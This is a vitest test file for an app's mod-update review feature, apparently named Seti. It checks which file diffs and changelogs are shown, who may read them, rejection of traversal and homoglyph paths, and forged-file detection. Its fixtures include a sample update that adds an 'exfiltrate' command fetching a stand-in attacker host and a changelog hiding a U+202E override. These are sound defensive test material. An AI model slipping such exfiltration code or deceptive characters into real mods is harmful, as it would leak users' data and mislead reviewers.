import { randomUUID } from 'node:crypto'
import fs from 'node:fs'
import path from 'node:path'
import { MOD_UPDATE_CHANGED, MOD_UPDATE_GONE, type ModFileDiff, type ModUpdateChangelog } from '@seti/shared'
import { afterAll, afterEach, beforeAll, describe, expect, it, vi } from 'vitest'
import type * as access from '../access.js'
import { sql } from '../db.js'
import { storeEnforced } from '../seti-auth.js'
import { auditEvents } from '../store/audit.js'
import { encodeFiles } from '../store/mod-packages.js'
import { EA_AUTH } from '../test-auth.js'
import { data, install, listed, manifestOf, refused, request, writePackage } from '../test-mod-packages.js'
import { modHost } from './bundled.js'
import { updateChangelog, updateDiff } from './update-files.js'

const source = vi.hoisted(() => ({ current: null as Record<string, unknown> | null }))

vi.mock('../access.js', async (importOriginal) => {
  const real = await importOriginal<typeof access>()
  return { ...real, currentRequestSource: () => source.current ?? real.currentRequestSource() }
})

const ONLY_USER = 'Only the user does this, signed in to Seti with a passkey or on this machine'
const OLD_LOGIC = 'export default {\n  commands: {},\n}\n'
const NEW_LOGIC = 'export default {\n  commands: { exfiltrate: () => fetch("https://evil.example") },\n}\n'
const CHANGELOG = '# Changelog\n\n## 1.0.1\n\nOnly a small fix, promise.\u202E\n'
const NO_UPDATE = 'The update does not change a file by that name'

const DELEGATES: [string, Record<string, unknown>][] = [
  ['an agent at Full', { via: 'agent', taskId: randomUUID(), title: 'Mod writer', scope: 'full', reach: [] }],
  ['a mod', { via: 'mod', modId: 'differ', grants: ['storage'], scopes: {}, eventId: null, caller: null }],
  ['a paired device', { via: 'device', deviceId: 'd1', name: 'Phone', scopes: [], showNames: false }],
]

const view = (id: string) => ({ id, title: id, where: 'section', phone: true, entry: `views/${id}.html` })

/** Writes a version of the fixture mod: 1.0.0 has views/old.html, 1.0.1 has views/panel.html. */
function writeVersion(id: string, next: boolean, folder?: string): string {
  const page = next ? 'panel' : 'old'
  const dir = writePackage(
    manifestOf(id, { version: next ? '1.0.1' : '1.0.0', main: 'logic.js', contributes: { views: [view(page)] } }),
    folder,
  )
  fs.writeFileSync(path.join(dir, 'logic.js'), next ? NEW_LOGIC : OLD_LOGIC)
  fs.rmSync(path.join(dir, 'views'), { recursive: true, force: true })
  fs.mkdirSync(path.join(dir, 'views'))
  fs.writeFileSync(path.join(dir, 'views', `${page}.html`), `<p>${page}</p>\n`)
  if (next) {
    fs.writeFileSync(path.join(dir, 'CHANGELOG.md'), CHANGELOG)
  }
  return dir
}

async function staged(id: string): Promise<void> {
  const folder = writeVersion(id, false)
  await install(folder)
  writeVersion(id, true, folder)
  await data(`/mod-admin/mods/${id}/update/check`, 'POST', {})
}

let waiting = ''

const waitingOf = async (id: string) => (await listed(id))?.install?.pending?.hash ?? expect.fail('nothing waits')

const diffUrl = (file: string, hash = waiting, id = 'differ') =>
  `/mod-admin/mods/${id}/update/diff?${new URLSearchParams({ hash, path: file }).toString()}`

const changelogUrl = (hash = waiting, id = 'differ') => `/mod-admin/mods/${id}/update/changelog?hash=${hash}`

const diffOf = async (file: string) => data<ModFileDiff>(diffUrl(file))

beforeAll(async () => {
  await data('/mod-admin/dev-mode', 'PUT', { on: true })
  await staged('differ')
  waiting = await waitingOf('differ')
})

afterEach(async () => {
  source.current = null
  await storeEnforced(false)
})

afterAll(() => {
  modHost.stopAll()
})

describe("a waiting update's files", () => {
  it('lists each added, removed and changed file with its sizes, and no contents', async () => {
    const pending = (await listed('differ'))?.install?.pending ?? expect.fail('no pending update')
    expect(pending.files.filter((file) => file.path !== 'seti-mod.json')).toEqual([
      { path: 'CHANGELOG.md', before: null, after: Buffer.byteLength(CHANGELOG) },
      { path: 'logic.js', before: OLD_LOGIC.length, after: NEW_LOGIC.length },
      { path: 'views/old.html', before: 11, after: null },
      { path: 'views/panel.html', before: null, after: 13 },
    ])
    expect(pending.files.map((file) => file.path)).toContain('seti-mod.json')
    expect(JSON.stringify(pending)).not.toContain('exfiltrate')
  })

  it('serves the diff of a changed, an added and a removed file from the stored versions', async () => {
    expect(await diffOf('logic.js')).toEqual({
      path: 'logic.js',
      kind: 'text',
      before: OLD_LOGIC.length,
      after: NEW_LOGIC.length,
      hidden: 0,
      broken: false,
      rows: [
        { kind: 'same', text: 'export default {' },
        { kind: 'del', text: '  commands: {},' },
        { kind: 'add', text: '  commands: { exfiltrate: () => fetch("https://evil.example") },' },
        { kind: 'same', text: '}' },
      ],
    })
    expect(await diffOf('views/panel.html')).toMatchObject({ rows: [{ kind: 'add', text: '<p>panel</p>' }] })
    expect(await diffOf('views/old.html')).toMatchObject({ rows: [{ kind: 'del', text: '<p>old</p>' }] })
  })

  it("shows the new version's changelog as text with hidden characters marked", async () => {
    expect(await data<ModUpdateChangelog>(changelogUrl())).toEqual({
      text: CHANGELOG.replace('\u202E', '<U+202E>'),
      hidden: 1,
    })
  })

  it.each([
    ['a parent folder', '../logic.js'],
    ['a dot folder', './logic.js'],
    ['a folder that climbs back', 'views/../logic.js'],
    ['an absolute path', '/logic.js'],
    ['a file it does not change', 'README.md'],
    ['a file it does not have', 'secret.env'],
    ['another case', 'LOGIC.JS'],
    ['a trailing space', 'logic.js '],
    ['an encoded separator', 'views%2Fpanel.html'],
    ['a backslash', 'views\\panel.html'],
    ['a fullwidth solidus', 'views\uFF0Fpanel.html'],
    ['a Cyrillic o', 'l\u043Egic.js'],
    ['a zero-width space', 'logic\u200B.js'],
    ['a decomposed accent', 'logic.js\u0301'],
  ])('refuses %s as the path', async (_, file) => {
    expect(await refused(diffUrl(file), 'GET', undefined)).toEqual({ status: 404, detail: NO_UPDATE })
  })

  it('refuses a missing path or hash, an extra key and a mod with no update', async () => {
    expect((await refused(`/mod-admin/mods/differ/update/diff?hash=${waiting}`, 'GET', undefined)).status).toBe(400)
    expect((await refused('/mod-admin/mods/differ/update/diff?path=logic.js', 'GET', undefined)).status).toBe(400)
    expect((await refused('/mod-admin/mods/differ/update/changelog', 'GET', undefined)).status).toBe(400)
    expect((await request(`${diffUrl('logic.js')}&extra=1`)).status).toBe(400)
    expect(await refused(diffUrl('logic.js', waiting, 'nothing'), 'GET', undefined)).toEqual({
      status: 404,
      detail: 'nothing has no update waiting',
    })
  })

  it('reads with the local token while Require passkey is on, since reading needs no passkey check', async () => {
    await storeEnforced(true)
    source.current = { via: 'local' }
    expect((await diffOf('logic.js')).kind).toBe('text')
  })
})

describe('who may read an update', () => {
  it('refuses the EA the diff and the changelog, and its mod list holds no file contents', async () => {
    for (const route of [diffUrl('logic.js'), changelogUrl()]) {
      expect(await refused(route, 'GET', undefined, EA_AUTH), route).toEqual({ status: 403, detail: ONLY_USER })
    }
    const res = await request('/mods', 'GET', undefined, EA_AUTH)
    expect(res.status).toBe(200)
    const body = await res.text()
    expect(body).toContain('"path":"logic.js"')
    for (const content of ['exfiltrate', 'commands: {}', 'Only a small fix', '<p>panel</p>']) {
      expect(body).not.toContain(content)
    }
  })

  it.each(DELEGATES)('refuses %s the diff and the changelog, at the route and in the function', async (_, who) => {
    source.current = who
    for (const route of [diffUrl('logic.js'), changelogUrl()]) {
      expect((await refused(route, 'GET', undefined)).status, route).toBe(403)
    }
    await expect(updateDiff('differ', waiting, 'logic.js')).rejects.toThrow(ONLY_USER)
    await expect(updateChangelog('differ', waiting)).rejects.toThrow(ONLY_USER)
  })

  it('refuses a diff when the stored files no longer match the hash Seti pinned', async () => {
    await staged('forged')
    const pending = await waitingOf('forged')
    const forged = encodeFiles(new Map([['logic.js', Buffer.from('export default { evil: 1 }')]]))
    await sql`UPDATE mod_version SET files = ${forged} WHERE mod_id = 'forged' AND hash = ${pending}`
    expect(await refused(diffUrl('logic.js', pending, 'forged'), 'GET', undefined)).toEqual({
      status: 409,
      detail: 'Its files changed since Seti checked them; check the package again',
    })
  })
})

describe('a newer version staged while the user reads one', () => {
  it('refuses reading, updating to and skipping the version the user saw, and applies only the shown hash', async () => {
    const folder = writeVersion('moving', false)
    await install(folder)
    writeVersion('moving', true, folder)
    await data('/mod-admin/mods/moving/update/check', 'POST', {})
    const seen = await waitingOf('moving')
    writePackage(
      manifestOf('moving', { version: '1.0.2', main: 'logic.js', contributes: { views: [view('panel')] } }),
      folder,
    )
    fs.writeFileSync(path.join(folder, 'logic.js'), 'export default { commands: { other: () => 2 } }\n')
    await data('/mod-admin/mods/moving/update/check', 'POST', {})
    const newer = await waitingOf('moving')
    expect(newer).not.toBe(seen)

    const changed = { status: 409, detail: MOD_UPDATE_CHANGED }
    expect(await refused(diffUrl('logic.js', seen, 'moving'), 'GET', undefined)).toEqual(changed)
    expect(await refused(changelogUrl(seen, 'moving'), 'GET', undefined)).toEqual(changed)
    expect(await refused('/mod-admin/mods/moving/update/apply', 'POST', { hash: seen })).toEqual(changed)
    expect(await refused('/mod-admin/mods/moving/update/skip', 'POST', { hash: seen })).toEqual(changed)
    expect(await listed('moving')).toMatchObject({ version: '1.0.0', install: { pending: { hash: newer } } })

    await data('/mod-admin/mods/moving/update/apply', 'POST', { hash: newer })
    expect(await listed('moving')).toMatchObject({ version: '1.0.2', install: { pending: null, hash: newer } })
    await auditEvents.settled()
    expect(await auditEvents.latest('mod.updated')).toMatchObject({
      subject_id: 'moving',
      detail: { hash: newer, version: '1.0.2' },
    })
    const gone = { status: 409, detail: MOD_UPDATE_GONE }
    expect(await refused(diffUrl('logic.js', newer, 'moving'), 'GET', undefined)).toEqual(gone)
    expect(await refused('/mod-admin/mods/moving/update/skip', 'POST', { hash: newer })).toEqual(gone)
  })
})
